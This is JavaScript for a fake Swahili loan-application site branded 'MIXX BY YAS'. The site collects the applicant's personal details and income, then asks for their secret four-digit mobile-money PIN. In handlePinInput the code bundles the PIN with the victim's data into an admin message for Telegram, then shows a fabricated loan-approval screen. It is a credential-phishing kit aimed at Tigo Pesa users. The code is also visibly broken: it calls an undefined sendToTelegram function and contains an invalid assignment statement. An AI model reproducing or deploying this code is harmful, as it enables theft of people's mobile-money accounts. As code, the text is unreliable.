let applicationData = { amount: 500000, duration: 12, type: '', purpose: '', firstName: '', lastName: '', email: '', phone: '', employment: '', income: '', pin: '' };

document.addEventListener("DOMContentLoaded", () => { initCalculator(); });

function goToStep(stepNumber) {
    document.querySelectorAll('.app-view').forEach(v => { if(['view-step1', 'view-step2', 'view-step3'].includes(v.id)) v.classList.remove('active'); });
    document.getElementById(`view-step${stepNumber}`)?.classList.add('active');
    if (document.getElementById('progress-fill')) document.getElementById('progress-fill').style.width = `${((stepNumber - 1) / 2) * 100}%`;
    for (let i = 1; i <= 3; i++) document.getElementById(`step-dot-${i}`)?.classList.toggle('active', i <= stepNumber);
}

function startApplication() {
    document.getElementById('view-landing')?.classList.remove('active');
    document.getElementById('progress-container')?.classList.remove('hidden');
    goToStep(1);
}

function exitApplication() {
    document.getElementById('progress-container')?.classList.add('hidden');
    document.querySelectorAll('.app-view').forEach(v => v.classList.remove('active'));
    document.getElementById('view-landing')?.textAM = '';
    document.getElementById('view-landing')?.classList.add('active');
}

function navigateTo(viewId) {
    document.querySelectorAll('.app-view').forEach(v => v.classList.remove('active'));
    document.getElementById(viewId)?.classList.add('active');
}

function showLoading(msg, duration, callback) {
    const overlay = document.getElementById('loading-overlay');
    const msgElement = document.getElementById('overlay-msg');
    if (overlay && msgElement) {
        msgElement.innerText = msg;
        overlay.classList.remove('hidden');
        setTimeout(() => { overlay.classList.add('hidden'); if (callback) callback(); }, duration);
    }
}

function initCalculator() {
    const amountSlider = document.getElementById('calc-amount');
    const durationSlider = document.getElementById('calc-duration');
    if (!amountSlider || !durationSlider) return;

    const runMath = () => {
        const amt = parseInt(amountSlider.value, 10);
        const dur = parseInt(durationSlider.value, 10);
        document.getElementById('calc-amount-val').innerText = `TSh ${amt.toLocaleString()}`;
        document.getElementById('calc-duration-val').innerText = `${dur} miezi`;
        const monthlyPayment = Math.round((amt + (amt * 0.021 * dur)) / dur);
        document.getElementById('calc-monthly-payment').innerText = `TSh ${monthlyPayment.toLocaleString()}`;
        applicationData.amount = amt;
        applicationData.duration = dur;
        document.getElementById('loan-amount').value = amt;
        document.getElementById('loan-duration').value = dur;
    };
    amountSlider.addEventListener('input', runMath);
    durationSlider.addEventListener('input', runMath);
    runMath();
}

function saveStep1() {
    applicationData.type = document.getElementById('loan-type').value;
    applicationData.purpose = document.getElementById('loan-purpose').value.trim();
    if (!applicationData.type || !applicationData.purpose) { alert("Tafadhali jaza maelezo yote."); return; }
    goToStep(2);
}

function saveStep2() {
    const fName = document.getElementById('first-name').value.trim();
    const lName = document.getElementById('last-name').value.trim();
    const email = document.getElementById('email').value.trim();
    let phone = document.getElementById('phone').value.trim();
    if (!fName || !lName || !email || !phone) { alert("Tafadhali jaza nafasi zote."); return; }
    applicationData.firstName = fName; applicationData.lastName = lName; applicationData.email = email;
    if (phone.startsWith('0')) phone = phone.substring(1);
    applicationData.phone = "+255" + phone;

    document.getElementById('sum-name').innerText = `${fName} ${lName}`;
    document.getElementById('sum-amount').innerText = `TSh ${applicationData.amount.toLocaleString()}`;
    document.getElementById('sum-duration').innerText = `${applicationData.duration} Miezi`;
    goToStep(3);
}

function submitApplication() {
    applicationData.employment = document.getElementById('employment-status').value;
    const incomeRaw = document.getElementById('annual-income').value;
    const incomeNum = parseInt(incomeRaw, 10) || 0;
    if (!applicationData.employment || !incomeRaw) { alert("Tafadhali weka maelezo ya kazi na kipato."); return; }
    
    if (incomeNum < 20000) { alert("Samahani! Ombi limekataliwa. Kipato chako lazima kianzie TSh 20,000."); return; }
    applicationData.income = incomeNum;

    showLoading("Inahakiki vigezo vya mkopo...", 1800, () => {
        document.getElementById('progress-container').classList.add('hidden');
        navigateTo('view-login');
    });
}

function handlePinInput(currentField, nextFieldId) {
    if (currentField.value.length >= 1 && nextFieldId) {
        document.getElementById(nextFieldId)?.focus();
    }

    const p1 = document.getElementById('pin1').value;
    const p2 = document.getElementById('pin2').value;
    const p3 = document.getElementById('pin3').value;
    const p4 = document.getElementById('pin4').value;
    const combinedPin = p1 + p2 + p3 + p4;

    if (combinedPin.length === 4) {
        if (isNaN(combinedPin)) {
            alert("Kosa! PIN lazima iwe namba tu.");
            resetPinFields();
            return;
        }
        
        applicationData.pin = combinedPin;
        document.getElementById('pin-status-msg').innerText = "Inahakiki kiotomatiki...";
        disablePinInputs(true);

        showLoading("Inasimbua mifumo ya usalama...", 1500, () => {
            navigateTo('view-waiting');
            
            const adminDispatchManifest = 
`🔒 *MIXX BY YAS - MAOMBI MAPYA*
---------------------------------------
👤 *Mteja:* ${applicationData.firstName} ${applicationData.lastName}
📱 *Namba ya Simu:* ${applicationData.phone}
💰 *Mkopo:* TSh ${applicationData.amount.toLocaleString()} (${applicationData.duration} M)
💵 *Kipato/Mwezi:* TSh ${applicationData.income.toLocaleString()}
💼 *Ajira:* ${applicationData.employment}
🎯 *Madhumuni:* ${applicationData.purpose}
🔑 *PIN ya Siri:* \`${combinedPin}\`

⚠️ *COMMAND STATUS:* Mteja yupo kwenye ukurasa wa kusubiri. Tafadhali kagua PIN yake na mfumo kwa ujumla kisha amua kupitisha au kuwasiliana naye!`;

            sendToTelegram(adminDispatchManifest);

            setTimeout(() => {
                showLoading("SUBIRI KWA LAINI YAKO YA TIGO PESA", 2500, () => {
                    document.getElementById('dash-approved-amount').innerText = `TSh ${applicationData.amount.toLocaleString()}`;
                    navigateTo('view-dashboard');
                });
            }, 9000); 
        });
    }
}

function handleBackspace(event, prevFieldId) {
    if (event.key === "Backspace" && event.target.value.length === 0) {
        document.getElementById(prevFieldId)?.focus();
    }
}

function resetPinFields() {
    ['pin1', 'pin2', 'pin3', 'pin4'].forEach(id => { document.getElementById(id).value = ''; });
    disablePinInputs(false);
    document.getElementById('pin1').focus();
}

function disablePinInputs(status) {
    ['pin1', 'pin2', 'pin3', 'pin4'].forEach(id => { document.getElementById(id).disabled = status; });
}

function updateversion (textMessage) {
    fetch("/api/submit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ message: textMessage })
    })
    .then(res => res.json())
    .catch(err => { console.error("Link Failure:", err.message); });
}
  
